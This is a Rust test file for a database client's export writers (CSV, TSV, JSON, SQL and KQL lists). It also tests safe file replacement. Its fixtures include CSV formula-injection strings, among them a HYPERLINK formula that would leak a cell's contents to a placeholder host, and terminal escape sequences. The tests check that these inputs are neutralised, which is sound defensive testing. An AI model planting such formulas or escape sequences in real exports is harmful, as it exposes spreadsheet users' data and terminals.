use super::*;
use crate::driver::Summary;
use crate::result::{ChunkBuilder, ResultState};
use std::path::PathBuf;

fn columns() -> Vec<Column> {
    vec![
        Column::new("id", "int", ColumnKind::Integer),
        Column::new("name", "text", ColumnKind::Text),
        Column::new("price", "numeric", ColumnKind::Decimal),
        Column::new("id", "bytea", ColumnKind::Binary),
    ]
}

fn chunk() -> Chunk {
    let mut b = ChunkBuilder::new(4);
    b.push_i64(1);
    b.push_text("plain");
    b.push_text("12.50");
    b.push_bytes(&[0xca, 0xfe]);
    b.end_row();
    b.push_i64(2);
    b.push_text("a,\"quoted\"\nline\ttab\\");
    b.push_null();
    b.push_null();
    b.end_row();
    b.push_i64(3);
    b.push_text("it's");
    b.push_text("-3");
    b.push_bytes(&[]);
    b.end_row();
    b.take().unwrap()
}

fn result() -> ResultSet {
    let mut rs = ResultSet::new(columns());
    rs.push(chunk());
    rs.set_state(ResultState::Complete);
    rs
}

fn run<S: Sink>(sink: &mut S) {
    sink.columns(&columns());
    assert!(matches!(sink.rows(chunk()), Flow::Continue));
    sink.done(&mut Summary::default());
}

fn csv(opts: CsvOptions) -> ExportSink<Vec<u8>> {
    ExportSink::new(Vec::new(), RowFormat::Csv(opts))
}

#[test]
fn csv_sink_follows_rfc_4180() {
    let mut s = csv(CsvOptions { bom: true, ..CsvOptions::default() });
    run(&mut s);
    let (bytes, rows) = s.finish().unwrap();
    assert_eq!(rows, 3);
    let text = String::from_utf8(bytes).unwrap();
    assert_eq!(text, "\u{feff}id,name,price,id\r\n1,plain,12.50,0xCAFE\r\n2,\"a,\"\"quoted\"\"\nline\ttab\\\",,\r\n3,it's,-3,0x\r\n");

    let mut s = csv(CsvOptions { delimiter: ';', crlf: false, header: false, bom: false, excel_safe: ExcelSafe::WithBom, null: String::new() });
    run(&mut s);
    let text = String::from_utf8(s.finish().unwrap().0).unwrap();
    assert!(text.starts_with("1;plain;12.50;0xCAFE\n2;\"a,"));
}

/// A small result with the cells that CSV must tell apart or guard.
fn tricky() -> (Vec<Column>, Chunk) {
    let cols = vec![Column::new("=name", "text", ColumnKind::Text), Column::new("n", "numeric", ColumnKind::Decimal)];
    let mut b = ChunkBuilder::new(2);
    for (t, n) in
        [("=HYPERLINK(\"https://x/?d=\"&C2, \"open\")", "-3"), ("+1-2", "+1.5e3"), ("@SUM(A1)", "1"), ("\tcmd", "2"), ("-1", "3"), ("", "4"), ("a=b", "5")]
    {
        b.push_text(t);
        b.push_text(n);
        b.end_row();
    }
    b.push_null();
    b.push_null();
    b.end_row();
    (cols, b.take().unwrap())
}

#[test]
fn csv_keeps_null_and_empty_text_apart() {
    let (cols, chunk) = tricky();
    let mut s = csv(CsvOptions { crlf: false, header: false, ..CsvOptions::default() });
    s.columns(&cols);
    s.rows(chunk);
    let text = String::from_utf8(s.finish().unwrap().0).unwrap();
    let lines: Vec<&str> = text.lines().collect();
    assert_eq!(lines[5], "\"\",4");
    assert_eq!(lines[7], ",");
    // Without the BOM nothing is guarded.
    assert!(lines[0].starts_with("\"=HYPERLINK"), "{text}");
}

/// One row of each kind of cell a NULL text must stay apart from: NULL, empty text, the texts
/// `NULL` and `\N`, and a number.
fn nullish() -> (Vec<Column>, Chunk) {
    let cols = vec![Column::new("t", "text", ColumnKind::Text), Column::new("n", "int", ColumnKind::Integer)];
    let mut b = ChunkBuilder::new(2);
    b.push_null();
    b.push_null();
    b.end_row();
    for t in ["", "NULL", "\\N", "null"] {
        b.push_text(t);
        b.push_i64(1);
        b.end_row();
    }
    (cols, b.take().unwrap())
}

/// NULL as each text the export dialog offers: unquoted, while text that is that text (and
/// empty text) is quoted, so the two stay apart in every choice.
#[test]
fn csv_writes_null_as_chosen() {
    let written = |null: &str| {
        let (cols, chunk) = nullish();
        let mut s = csv(CsvOptions { crlf: false, header: false, null: null.into(), ..CsvOptions::default() });
        s.columns(&cols);
        s.rows(chunk);
        String::from_utf8(s.finish().unwrap().0).unwrap()
    };
    assert_eq!(written(""), ",\n\"\",1\nNULL,1\n\\N,1\nnull,1\n", "the default: NULL is an empty field");
    assert_eq!(written("NULL"), "NULL,NULL\n\"\",1\n\"NULL\",1\n\\N,1\nnull,1\n");
    assert_eq!(written("\\N"), "\\N,\\N\n\"\",1\nNULL,1\n\"\\N\",1\nnull,1\n");
    assert_eq!(CsvOptions::default().null, "", "no existing export changes");
}

/// TSV writes NULL as chosen; a backslash in text is doubled, so only NULL reads as `\N`. Text
/// that is `NULL` reads as NULL does with the default, which TSV cannot quote (L19).
#[test]
fn tsv_writes_null_as_chosen() {
    let written = |null: &str| {
        let (cols, chunk) = nullish();
        let mut s = ExportSink::new(Vec::new(), RowFormat::Tsv(TsvOptions { header: false, null: null.into(), ..TsvOptions::default() }));
        s.columns(&cols);
        s.rows(chunk);
        String::from_utf8(s.finish().unwrap().0).unwrap()
    };
    assert_eq!(written("NULL"), "NULL\tNULL\n\t1\nNULL\t1\n\\\\N\t1\nnull\t1\n", "the default");
    assert_eq!(written("\\N"), "\\N\t\\N\n\t1\nNULL\t1\n\\\\N\t1\nnull\t1\n");
    assert_eq!(written(""), "\t\n\t1\nNULL\t1\n\\\\N\t1\nnull\t1\n");
    assert_eq!(TsvOptions::default().null, "NULL");
}

/// With the BOM (made for Excel) text that Excel would run as a formula gets a `'`; plain
/// numbers and text that only contains `=` do not.
#[test]
fn excel_safe_guards_formulas() {
    let (cols, chunk) = tricky();
    let mut s = csv(CsvOptions { bom: true, crlf: false, ..CsvOptions::default() });
    s.columns(&cols);
    s.rows(chunk.clone());
    let text = String::from_utf8(s.finish().unwrap().0).unwrap();
    assert_eq!(
        text,
        "\u{feff}'=name,n\n\"'=HYPERLINK(\"\"https://x/?d=\"\"&C2, \"\"open\"\")\",-3\n'+1-2,+1.5e3\n'@SUM(A1),1\n'\tcmd,2\n-1,3\n\"\",4\na=b,5\n,\n"
    );
    // It can also be chosen on its own, or turned off with the BOM on.
    let opts = CsvOptions { excel_safe: ExcelSafe::Always, ..CsvOptions::default() };
    assert!(opts.guards_formulas());
    let opts = CsvOptions { bom: true, excel_safe: ExcelSafe::Never, ..CsvOptions::default() };
    assert!(!opts.guards_formulas());
    let mut rs = ResultSet::new(cols);
    rs.push(chunk);
    rs.set_state(ResultState::Complete);
    let opts = CsvOptions { header: false, crlf: false, excel_safe: ExcelSafe::Always, ..CsvOptions::default() };
    let copied = copy_selection(&rs, [2], 0..1, &RowFormat::Csv(opts));
    assert_eq!(copied, "'@SUM(A1)\n");
}

#[test]
fn sql_lists_follow_the_dialect() {
    let cols = vec![Column::new("t", "text", ColumnKind::Text), Column::new("b", "bool", ColumnKind::Bool), Column::new("x", "bytea", ColumnKind::Binary)];
    let mut b = ChunkBuilder::new(3);
    b.push_text("C:\\tmp\\it's");
    b.push_bool(true);
    b.push_bytes(&[0xca, 0xfe]);
    b.end_row();
    b.push_text("Müller");
    b.push_bool(false);
    b.push_bytes(&[]);
    b.end_row();
    let mut rs = ResultSet::new(cols);
    rs.push(b.take().unwrap());
    rs.set_state(ResultState::Complete);
    let list = |cols: Range<usize>, d: sql::Dialect| copy_selection(&rs, 0..2, cols, &RowFormat::SqlList(d));
    let kql = |cols: Range<usize>| copy_selection(&rs, 0..2, cols, &RowFormat::KqlList);
    // A MySQL string with a backslash is put together so that a session with or without
    // NO_BACKSLASH_ESCAPES reads it alike; a PostgreSQL one, and its bytes, as escape strings,
    // which read alike whatever `standard_conforming_strings` is.
    assert_eq!(list(0..1, sql::Dialect::Mysql), "(_utf8mb4 X'433A5C746D705C69742773','Müller')");
    assert_eq!(list(0..1, sql::Dialect::Mssql), "('C:\\tmp\\it''s',N'Müller')");
    assert_eq!(list(0..1, sql::Dialect::Postgres), "(E'C:\\\\tmp\\\\it''s','Müller')");
    assert_eq!(list(1..2, sql::Dialect::Postgres), "(true,false)");
    assert_eq!(list(1..2, sql::Dialect::Sqlite), "(1,0)");
    assert_eq!(list(1..2, sql::Dialect::Mysql), "(1,0)");
    assert_eq!(list(1..2, sql::Dialect::Mssql), "(1,0)");
    assert_eq!(list(2..3, sql::Dialect::Postgres), "(E'\\\\xCAFE'::bytea,E'\\\\x'::bytea)");
    assert_eq!(list(2..3, sql::Dialect::Sqlite), "(X'CAFE',X'')");
    assert_eq!(list(2..3, sql::Dialect::Mysql), "(X'CAFE',X'')");
    assert_eq!(list(2..3, sql::Dialect::Mssql), "(0xCAFE,0x)");
    // KQL escapes with a backslash, and has no binary literal: bytes go as their hex text.
    assert_eq!(kql(0..1), "('C:\\\\tmp\\\\it\\'s','Müller')");
    assert_eq!(kql(1..2), "(true,false)");
    assert_eq!(kql(2..3), "('0xCAFE','0x')");

    // KQL `in (...)` wraps datetime, guid and timespan values in their typed literals.
    let typed_cols = vec![
        Column::new("ts", "datetime", ColumnKind::TimestampTz),
        Column::new("id", "guid", ColumnKind::Uuid),
        Column::new("dur", "timespan", ColumnKind::Interval),
    ];
    let mut tb = ChunkBuilder::new(3);
    tb.push_text("2026-12-01T10:00:00Z");
    tb.push_text("aaaaaaaa-1111-4111-8111-aaaaaaaaaaaa");
    tb.push_text("00:05:00");
    tb.end_row();
    let mut trs = ResultSet::new(typed_cols);
    trs.push(tb.take().unwrap());
    trs.set_state(ResultState::Complete);
    assert_eq!(copy_selection(&trs, 0..1, 0..1, &RowFormat::KqlList), "(datetime(2026-12-01T10:00:00Z))");
    assert_eq!(copy_selection(&trs, 0..1, 1..2, &RowFormat::KqlList), "(guid(aaaaaaaa-1111-4111-8111-aaaaaaaaaaaa))");
    assert_eq!(copy_selection(&trs, 0..1, 2..3, &RowFormat::KqlList), "(timespan(00:05:00))");
}

#[test]
fn json_lines_sink_types_values() {
    let mut s = ExportSink::new(Vec::new(), RowFormat::JsonLines);
    run(&mut s);
    let text = String::from_utf8(s.finish().unwrap().0).unwrap();
    let lines: Vec<&str> = text.lines().collect();
    assert_eq!(lines[0], r#"{"id":1,"name":"plain","price":12.50,"id_2":"0xCAFE"}"#);
    assert_eq!(lines[1], r#"{"id":2,"name":"a,\"quoted\"\nline\ttab\\","price":null,"id_2":null}"#);
    assert_eq!(lines[2], r#"{"id":3,"name":"it's","price":-3,"id_2":"0x"}"#);
}

#[test]
fn tsv_sink_escapes() {
    let mut s = ExportSink::new(Vec::new(), RowFormat::Tsv(TsvOptions::default()));
    run(&mut s);
    let text = String::from_utf8(s.finish().unwrap().0).unwrap();
    assert_eq!(text, "id\tname\tprice\tid\n1\tplain\t12.50\t0xCAFE\n2\ta,\"quoted\"\\nline\\ttab\\\\\tNULL\tNULL\n3\tit's\t-3\t0x\n");
}

/// On a terminal no control character of a value or a column's name reaches it; the tabs and
/// line breaks between cells and rows stay, and so does the text a reader sees. Anywhere else
/// each value is written byte for byte.
#[test]
fn tsv_for_a_terminal_escapes_control_characters() {
    let name = "n\u{1b}]0;title\u{7}";
    let cols = [Column::new(name, "text", ColumnKind::Text)];
    let text = "\u{1b}[2J\u{9b}31m\u{7f}\u{8} \\ Zürich\u{202e}\n";
    let written = |terminal: bool| {
        let mut b = ChunkBuilder::new(cols.len());
        b.push_text(text);
        b.end_row();
        let mut s = ExportSink::new(Vec::new(), RowFormat::Tsv(TsvOptions { terminal, ..TsvOptions::default() }));
        s.columns(&cols);
        s.rows(b.take().unwrap());
        String::from_utf8(s.finish().unwrap().0).unwrap()
    };
    assert_eq!(written(true), "n\\u{1b}]0;title\\u{7}\n\\u{1b}[2J\\u{9b}31m\\u{7f}\\u{8} \\\\ Zürich\u{202e}\\n\n");
    assert_eq!(written(false), "n\u{1b}]0;title\u{7}\n\u{1b}[2J\u{9b}31m\u{7f}\u{8} \\\\ Zürich\u{202e}\\n\n");
    assert!(!TsvOptions::default().terminal, "what the app copies and saves stays as it is");
}

#[test]
fn sinks_report_write_errors() {
    #[derive(Debug)]
    struct Broken;
    impl Write for Broken {
        fn write(&mut self, _: &[u8]) -> io::Result<usize> {
            Err(io::Error::other("disk full"))
        }
        fn flush(&mut self) -> io::Result<()> {
            Ok(())
        }
    }
    let mut s = ExportSink::new(Broken, RowFormat::Tsv(TsvOptions::default()));
    s.columns(&columns());
    assert!(matches!(s.rows(chunk()), Flow::Stop));
    assert_eq!(s.finish().unwrap_err().to_string(), "disk full");
}

#[test]
fn selections_copy_in_every_format() {
    let rs = result();
    let all = || 0..rs.rows();
    let tsv = RowFormat::SpreadsheetTsv { header: false };
    let mssql = RowFormat::SqlList(sql::Dialect::Mssql);
    assert_eq!(copy_selection(&rs, all(), 0..2, &tsv), "1\tplain\n2\t\"a,\"\"quoted\"\"\nline\ttab\\\"\n3\tit's\n");
    assert_eq!(copy_selection(&rs, [2, 0], 0..1, &RowFormat::SpreadsheetTsv { header: true }), "id\n3\n1\n");
    assert_eq!(copy_selection(&rs, [0], 1..3, &RowFormat::Csv(CsvOptions::clipboard())), "name,price\nplain,12.50\n");
    assert_eq!(
        copy_selection(&rs, [0, 1], 0..3, &RowFormat::JsonArray),
        "[\n  {\"id\": 1, \"name\": \"plain\", \"price\": 12.50},\n  {\"id\": 2, \"name\": \"a,\\\"quoted\\\"\\nline\\ttab\\\\\", \"price\": null}\n]"
    );
    assert_eq!(copy_selection(&rs, [], 0..3, &RowFormat::JsonArray), "[]");
    assert_eq!(copy_selection(&rs, all(), 0..1, &mssql), "(1,2,3)");
    assert_eq!(copy_selection(&rs, all(), 2..3, &mssql), "(12.50,-3)");
    assert_eq!(copy_selection(&rs, [2, 0, 2], 1..2, &mssql), "('it''s','plain')");
    assert_eq!(copy_selection(&rs, all(), 3..4, &mssql), "(0xCAFE,0x)");
    assert_eq!(copy_selection(&rs, [7], 0..9, &tsv), "");
}

/// Every format is written by one row writer: a sink streaming a result writes what a copy of
/// all its rows gives.
#[test]
fn a_sink_writes_what_a_copy_of_every_row_gives() {
    let rs = result();
    let formats = [
        RowFormat::Csv(CsvOptions { bom: true, delimiter: ';', ..CsvOptions::default() }),
        RowFormat::JsonLines,
        RowFormat::Tsv(TsvOptions { header: false, null: "\\N".into(), ..TsvOptions::default() }),
        RowFormat::SpreadsheetTsv { header: true },
        RowFormat::JsonArray,
        RowFormat::SqlList(sql::Dialect::Postgres),
        RowFormat::KqlList,
    ];
    for format in formats {
        let mut s = ExportSink::new(Vec::new(), format.clone());
        run(&mut s);
        let (bytes, rows) = s.finish().unwrap();
        assert_eq!(rows, 3, "{format:?}");
        assert_eq!(String::from_utf8(bytes).unwrap(), copy_selection(&rs, 0..3, 0..4, &format), "{format:?}");
    }
}

/// What each writer makes of a number column's text (quality review Q27). Whether a text is a
/// number is [`number`]'s one decision, which the sort and the grid follow too, and JSON, the
/// SQL list and Local write every text it reads as one as a number. JSON and the SQL list keep
/// the text as the server sent it where it is a number in their grammar (`12.50` keeps its
/// zero, `1.0e-05` its exponent), and write its plain spelling otherwise
/// ([`Decimal::canonical`]: `+5` is `5`, `.5` is `0.5`). A float's NaN and infinities, also when
/// sent as text, are written as a float is: JSON's null, a quoted value in a SQL list. Local
/// stores a number as SQLite's number where that holds it exactly. CSV writes the text as sent,
/// and its formula guard leaves alone text that is simply a number.
#[test]
fn number_text_as_each_writer_takes_it() {
    use crate::local::{LocalValue as L, local_value};
    let kind = ColumnKind::Decimal;
    let one = |text: &str| {
        let mut rs = ResultSet::new(vec![Column::new("n", "numeric", kind)]);
        let mut b = ChunkBuilder::new(1);
        b.push_text(text);
        b.end_row();
        rs.push(b.take().unwrap());
        rs.set_state(ResultState::Complete);
        rs
    };
    let guard = RowFormat::Csv(CsvOptions { header: false, crlf: false, excel_safe: ExcelSafe::Always, ..CsvOptions::default() });
    // The text as sent, then what JSON, a SQL list (PostgreSQL), Local and Excel-safe CSV make
    // of it.
    let cases: [(&str, &str, &str, L, &str); 24] = [
        // In every grammar as sent.
        ("12.50", "12.50", "12.50", L::Real(12.5), "12.50"),
        ("-3", "-3", "-3", L::Integer(-3), "-3"),
        ("0.5", "0.5", "0.5", L::Real(0.5), "0.5"),
        ("-0.0", "-0.0", "-0.0", L::Integer(0), "-0.0"),
        // An exponent keeps its text where the grammar has it. Local holds what a double holds.
        ("1.0e-05", "1.0e-05", "1.0e-05", L::Real(1e-5), "1.0e-05"),
        ("-1.5E+3", "-1.5E+3", "-1.5E+3", L::Integer(-1500), "-1.5E+3"),
        ("1e99999999999999999999", "1e99999999999999999999", "1e99999999999999999999", L::Text("1e99999999999999999999".into()), "1e99999999999999999999"),
        // Spellings a grammar does not have: its plain spelling, the exponent as written.
        ("+5", "5", "5", L::Integer(5), "+5"),
        (".5", "0.5", ".5", L::Real(0.5), ".5"),
        ("5.", "5", "5.", L::Integer(5), "5."),
        ("007", "7", "007", L::Integer(7), "007"),
        ("00.50", "0.5", "00.50", L::Real(0.5), "00.50"),
        (" 5", "5", "5", L::Integer(5), " 5"),
        ("-5 ", "-5", "-5", L::Integer(-5), "'-5 "),
        ("+1.50e3", "1.5e3", "1.5e3", L::Integer(1500), "+1.50e3"),
        (".5e-3", "0.5e-3", ".5e-3", L::Real(0.0005), ".5e-3"),
        // NaN and the infinities are floats. Local keeps a decimal's as text, which makes its
        // column exact text.
        ("NaN", "null", "'NaN'", L::Text("NaN".into()), "NaN"),
        ("-Infinity", "null", "'-Infinity'", L::Text("-Infinity".into()), "'-Infinity"),
        ("inf", "null", "'Infinity'", L::Text("inf".into()), "inf"),
        // No number: text everywhere.
        ("$5.00", "\"$5.00\"", "'$5.00'", L::Text("$5.00".into()), "$5.00"),
        ("1 e5", "\"1 e5\"", "'1 e5'", L::Text("1 e5".into()), "1 e5"),
        ("-1 e5", "\"-1 e5\"", "'-1 e5'", L::Text("-1 e5".into()), "'-1 e5"),
        ("1e", "\"1e\"", "'1e'", L::Text("1e".into()), "1e"),
        ("", "\"\"", "''", L::Text("".into()), "\"\""),
    ];
    for (text, json, sql, local, csv) in cases {
        let rs = one(text);
        assert_eq!(copy_selection(&rs, [0], 0..1, &RowFormat::JsonLines), format!("{{\"n\":{json}}}\n"), "{text:?} in JSON");
        assert_eq!(copy_selection(&rs, [0], 0..1, &RowFormat::SqlList(sql::Dialect::Postgres)), format!("({sql})"), "{text:?} in a SQL list");
        assert_eq!(local_value(kind, Cell::Text(text), false), local, "{text:?} in Local");
        assert_eq!(copy_selection(&rs, [0], 0..1, &guard), format!("{csv}\n"), "{text:?} in Excel-safe CSV");
        // A number to the one decision is a number in JSON.
        assert_eq!(number(kind, Cell::Text(text)).is_some(), !json.starts_with('"'), "{text:?} as a number");
    }
    // NaN and the infinities as floats: JSON's null, and a quoted string in a SQL list as for
    // their text. In Excel-safe CSV (B43) a float is guarded as its text is: `-Infinity` gets
    // its `'`, which Excel would read as a formula and show as `#NAME?`; `NaN` and `Infinity`
    // start like no formula and stay as they are.
    let mut rs = ResultSet::new(vec![Column::new("f", "float8", ColumnKind::Float)]);
    let mut b = ChunkBuilder::new(1);
    for f in [f64::NEG_INFINITY, f64::NAN, f64::INFINITY, -1.5] {
        b.push_f64(f);
        b.end_row();
    }
    rs.push(b.take().unwrap());
    rs.set_state(ResultState::Complete);
    assert_eq!(copy_selection(&rs, [0], 0..1, &RowFormat::JsonLines), "{\"f\":null}\n");
    assert_eq!(copy_selection(&rs, [0], 0..1, &RowFormat::SqlList(sql::Dialect::Postgres)), "('-Infinity')");
    assert_eq!(copy_selection(&rs, 0..4, 0..1, &guard), "'-Infinity\nNaN\nInfinity\n-1.5\n");
}

/// A folder of its own for a test, removed at the end.
struct Dir(PathBuf);

impl Dir {
    fn new(name: &str) -> Dir {
        static SEQ: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
        let n = SEQ.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("kvero-core-export-{name}-{}-{n}", std::process::id()));
        kvero_platform::paths::create_private_dir(&dir).unwrap();
        Dir(dir)
    }
}

impl Drop for Dir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// Writes `text` into a new export to `target` and puts it in place.
fn export(target: &Path, text: &str) -> io::Result<()> {
    let mut f = ExportFile::create(target)?;
    f.write_all(text.as_bytes())?;
    f.commit()
}

/// A file that is there is replaced only by a complete export, with one private to the user;
/// an export given up leaves it as it was and no temporary file behind.
#[test]
fn replacing_a_file() {
    let dir = Dir::new("replace");
    let path = dir.0.join("x.csv");
    std::fs::write(&path, "the old export\n").unwrap();
    let mut given_up = ExportFile::create(&path).unwrap();
    given_up.write_all(b"half of the new one").unwrap();
    assert_eq!(part_files(&path), [given_up.part().to_path_buf()]);
    drop(given_up);
    assert_eq!(std::fs::read(&path).unwrap(), b"the old export\n", "the old file stays");
    assert!(part_files(&path).is_empty());
    export(&path, "id\tname\n1\ta;b\n").unwrap();
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "id\tname\n1\ta;b\n");
    if let Some(m) = kvero_platform::paths::mode(&path) {
        assert_eq!(m, 0o600, "customer data, private to the user");
    }
    assert!(part_files(&path).is_empty());
}

/// Two exports to one file at once (from two windows) each write a temporary file of their
/// own: the one that completes last is the file, and neither writes into the other's. One
/// left by a process that is gone is removed; one of a running process stays.
#[test]
fn exports_to_one_file_at_once() {
    let dir = Dir::new("twice");
    let path = dir.0.join("report.tsv");
    let gone = dir.0.join(format!(".report.tsv.999999999-0{PART_SUFFIX}"));
    let running = dir.0.join(format!(".report.tsv.{}-999999{PART_SUFFIX}", std::process::id()));
    std::fs::write(&gone, "left by a crash").unwrap();
    std::fs::write(&running, "under way").unwrap();
    let mut a = ExportFile::create(&path).unwrap();
    let mut b = ExportFile::create(&path).unwrap();
    assert!(!gone.exists() && running.exists());
    assert_ne!(a.part(), b.part());
    a.write_all(b"id\nAAAAAAAA\n").unwrap();
    b.write_all(b"id\nB\n").unwrap();
    a.commit().unwrap();
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "id\nAAAAAAAA\n");
    b.commit().unwrap();
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "id\nB\n");
    assert_eq!(part_files(&path), [running]);
}

/// What is still buffered when the export completes is written out and on disk before the
/// file takes the target's place (`commit` syncs it, as `paths::replace` does): the
/// target never holds less than all of it.
#[test]
fn a_complete_export_is_on_disk_before_it_takes_the_place() {
    let dir = Dir::new("sync");
    let path = dir.0.join("big.tsv");
    let rows: Vec<String> = (0..40_000).map(|i| format!("{i}\trow {i}\n")).collect();
    let mut f = ExportFile::create(&path).unwrap();
    // A row at a time, as the sink writes.
    for row in &rows {
        f.write_all(row.as_bytes()).unwrap();
    }
    let rows = rows.concat();
    assert!(rows.len() > 256 * 1024, "more than the buffer holds");
    let on_disk = std::fs::metadata(f.part()).unwrap().len();
    assert!(on_disk < rows.len() as u64, "part of it is still buffered: {on_disk}");
    f.commit().unwrap();
    assert_eq!(std::fs::read_to_string(&path).unwrap(), rows);
    assert!(part_files(&path).is_empty());
}

/// An export to a symbolic link (a file kept elsewhere, as stow does) replaces the file at
/// the end of the links, which stay links, as a saved `.sql` file does. Its temporary file
/// sits beside that file, so the rename stays within one file system; one given up leaves
/// that file as it was, and a stale one beside it is removed.
#[cfg(unix)]
#[test]
#[allow(deprecated)] // `soft_link` is the portable way to make a link for the test.
fn an_export_through_a_symbolic_link_keeps_the_link() {
    let dir = Dir::new("link");
    let kept = dir.0.join("kept");
    kvero_platform::paths::create_private_dir(&kept).unwrap();
    let real = kept.join("report.csv");
    std::fs::write(&real, "the old export\n").unwrap();
    let link = dir.0.join("report.csv");
    std::fs::soft_link("kept/report.csv", &link).unwrap();
    let second = dir.0.join("latest.csv");
    std::fs::soft_link(&link, &second).unwrap();
    let is_link = |p: &Path| std::fs::symlink_metadata(p).unwrap().file_type().is_symlink();
    let gone = kept.join(format!(".report.csv.999999999-0{PART_SUFFIX}"));
    std::fs::write(&gone, "left by a crash").unwrap();

    export(&second, "id\n1\n").unwrap();
    assert!(is_link(&second) && is_link(&link), "the links stay links");
    assert_eq!(std::fs::read_to_string(&real).unwrap(), "id\n1\n", "the file at their end has the export");
    if let Some(m) = kvero_platform::paths::mode(&real) {
        assert_eq!(m, 0o600, "customer data, private to the user");
    }
    assert!(!gone.exists(), "the stale temporary file beside the file is removed");

    let mut given_up = ExportFile::create(&link).unwrap();
    assert_eq!(given_up.part().parent(), Some(kept.as_path()), "beside the file, not the link");
    assert_eq!(part_files(&link), [given_up.part().to_path_buf()]);
    given_up.write_all(b"half of the new one").unwrap();
    drop(given_up);
    assert_eq!(std::fs::read_to_string(&real).unwrap(), "id\n1\n", "the file stays as it was");
    assert!(is_link(&link) && part_files(&link).is_empty() && part_files(&real).is_empty());
    let mut names: Vec<_> = std::fs::read_dir(&dir.0).unwrap().map(|e| e.unwrap().file_name()).collect();
    names.sort();
    assert_eq!(names, ["kept", "latest.csv", "report.csv"], "nothing is left beside the links");
}

#[test]
fn a_values_table_copy_is_checked() {
    let cols = vec![Column::new("id", "int", ColumnKind::Integer), Column::new("d", "date", ColumnKind::Date)];
    let mut b = ChunkBuilder::new(2);
    b.push_i64(1);
    b.push_text("2026-12-05");
    b.end_row();
    b.push_i64(2);
    b.push_text("infinity");
    b.end_row();
    let mut rs = ResultSet::new(cols);
    rs.push(b.take().unwrap());
    rs.set_state(ResultState::Complete);
    let mssql = RowFormat::ValuesTable(Dialect::of(sql::Dialect::Mssql));
    assert_eq!(try_copy_selection(&rs, [0], 0..2, &mssql).unwrap(), "(VALUES\n  (1, '2026-12-05')\n) AS u (id, d)");
    // Only PostgreSQL holds infinity: the copy says which row and column, not the value.
    assert_eq!(try_copy_selection(&rs, 0..2, 0..2, &mssql).unwrap_err(), "Row 2: d is infinity, which only PostgreSQL holds");
    let pg = RowFormat::ValuesTable(Dialect::of(sql::Dialect::Postgres));
    assert!(try_copy_selection(&rs, 0..2, 0..2, &pg).unwrap().contains("(2, 'infinity')"));
    assert_eq!(try_copy_selection(&rs, Vec::<u64>::new(), 0..2, &pg).unwrap_err(), "No rows to copy");
    // An export in the format fails as a write would.
    let mut sink = ExportSink::new(Vec::new(), mssql);
    sink.columns(rs.columns());
    let mut b = ChunkBuilder::new(2);
    b.push_i64(2);
    b.push_text("infinity");
    b.end_row();
    let _ = sink.rows(b.take().unwrap());
    sink.done(&mut Summary::default());
    assert_eq!(sink.finish().unwrap_err().kind(), std::io::ErrorKind::InvalidData);
}
